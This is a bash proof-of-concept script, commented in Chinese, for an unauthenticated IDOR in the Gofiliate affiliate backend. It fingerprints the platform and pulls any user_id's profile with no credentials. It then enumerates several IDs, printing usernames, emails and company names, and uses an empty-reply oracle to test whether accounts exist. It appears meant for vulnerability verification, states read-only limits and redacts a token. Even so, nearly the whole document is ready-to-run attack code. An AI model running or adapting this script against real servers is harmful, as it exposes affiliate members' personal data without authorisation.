#!/usr/bin/env bash
# Gofiliate 联盟后台 /affiliate/account/user-profile/{user_id} 零鉴权 IDOR —— 三步定性脚本
# 用法: bash gofiliate_user_profile_idor.sh http://<IP>:8081 [user_id]
# 前置: 源站可达（对外常为 https://api.<主域>/affiliate 的源站实现）；零账号 / 零 Cookie / 零 Authorization
# 铁律: 全程 curl -sk --noproxy '*' 直连（mitm 代理会改写 JSON / TLS EOF = 假阴性）；串行 >=3s，只做点值抽样
set -u

H="${1:-http://127.0.0.1:8081}"; H="${H%/}"
UID_="${2:-1}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C="curl -sk --noproxy '*' -A $UA --max-time 20"
OUT="./gofiliate_idor_$(date +%s)"; mkdir -p "$OUT"

echo "=== 0) 指纹：必须看到 X-Powered-By: Gofiliate，否则不是本平台，收手换路径族 ==="
$C -D "$OUT/root.hdr" -o /dev/null -w 'GET / -> %{http_code} %{size_download}B\n' "$H/" || true
grep -i 'x-powered-by' "$OUT/root.hdr" || echo "  [!] 未见 X-Powered-By"

echo
echo "=== 1) 主判据：零凭据读任意 user_id 的联盟账号档案 ==="
$C -D "$OUT/u.hdr" -o "$OUT/u_${UID_}.json" \
  -w "GET /affiliate/account/user-profile/${UID_} -> HTTP=%{http_code} SIZE=%{size_download} CT=%{content_type}\n" \
  "$H/affiliate/account/user-profile/${UID_}"
echo "--- 响应头要点 ---"
grep -iE 'x-powered-by|access-control-allow-origin|content-type' "$OUT/u.hdr" || true
echo "--- 档案结构 ---"
python3 - "$OUT/u_${UID_}.json" <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1], encoding='utf-8'))
except Exception as e:
    print("  [!] body 不是 JSON：", e); sys.exit(0)
acc = d.get('account') or {}
print("  account.user_id   =", acc.get('user_id'))
print("  account.username  =", acc.get('username'))
print("  account.status    =", acc.get('status'))
print("  account.unsecure_token = <REDACTED>" if acc.get('unsecure_token') else "  account.unsecure_token = (empty)")
keys = [it.get('key') for it in (d.get('details') or [])]
print("  details keys      =", ",".join(k for k in keys if k))
PY

echo
echo "=== 2) 遍历：只换 path 末端 user_id，仍无任何凭据（全部 200 且档案各不相同 = 非静态回显） ==="
for i in 100 101 102; do
  $C -o "$OUT/u_$i.json" -w "  user_id=$i -> HTTP=%{http_code} SIZE=%{size_download}B\n" \
    "$H/affiliate/account/user-profile/$i"
  python3 - "$OUT/u_$i.json" <<'PY' 2>/dev/null
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8'))
a = d.get('account') or {}
det = {x.get('key'): x.get('value') for x in (d.get('details') or [])}
print("     username=%s status=%s email=%s company=%s" % (
    a.get('username'), a.get('status'), det.get('email'), det.get('company_name')))
PY
done

echo
echo "=== 3) 阴阳对照（必做）：同服务同 /affiliate 前缀的兄弟路由应全部 401 ==="
for p in settings/brands settings/active-languages settings/payment-types settings/products \
         reports/breakdown media/adverts media/campaigns media/text-links media/server \
         account/commission-list/1 account/campaign-list/1 account/country-list/1; do
  $C -o "$OUT/neg401.json" -w "  /affiliate/$p -> %{http_code} %{size_download}B  " "$H/affiliate/$p"
  head -c 90 "$OUT/neg401.json" 2>/dev/null; echo
done
echo "  期望: 12 条全 401 / 65B  {\"code\":401,\"message\":\"Account access token is no longer valid.\"}"
echo "  全 200 => 整站无鉴权（另立条目）；全 404 => 路径族不对"

echo
echo "=== 4) 阴性基线：排除 Go 兜底路由 ==="
for p in /affiliate/account/user-profile /affiliate/zzz-nope/1; do
  $C -o "$OUT/n404.body" -w "  $p -> %{http_code} %{size_download}B\n" "$H$p"
done
echo "  期望: 均 404 / 19B \"404 page not found\""

echo
echo "=== 5) 存在性 oracle：200=存在，后端直接断连=不存在（curl exit 52） ==="
$C -o /dev/null -w "  exists(user_id=101) -> %{http_code} %{size_download}B\n" "$H/affiliate/account/user-profile/101"
$C -o /dev/null -w "  absent(user_id=500) -> %{http_code} %{size_download}B\n" "$H/affiliate/account/user-profile/500"; rc=$?
echo "  absent 的 curl exit code = $rc  （52 = Empty reply from server，即后端查不到记录就断开）"

echo
echo "=== 结论 ==="
echo "  ① 200 + ~2KB JSON + X-Powered-By: Gofiliate …… 命中：零凭据读任意 user_id 的完整联盟会员 PII"
echo "  ② 兄弟路由 401/65B                        …… 单路由漏挂鉴权，排除整站匿名"
echo "  ③ 兄弟路径 404/19B                        …… 非兜底页"
echo "  产物: $OUT"
echo "  边界: 纯读；unsecure_token 未验证可作 access token；严禁批量导库"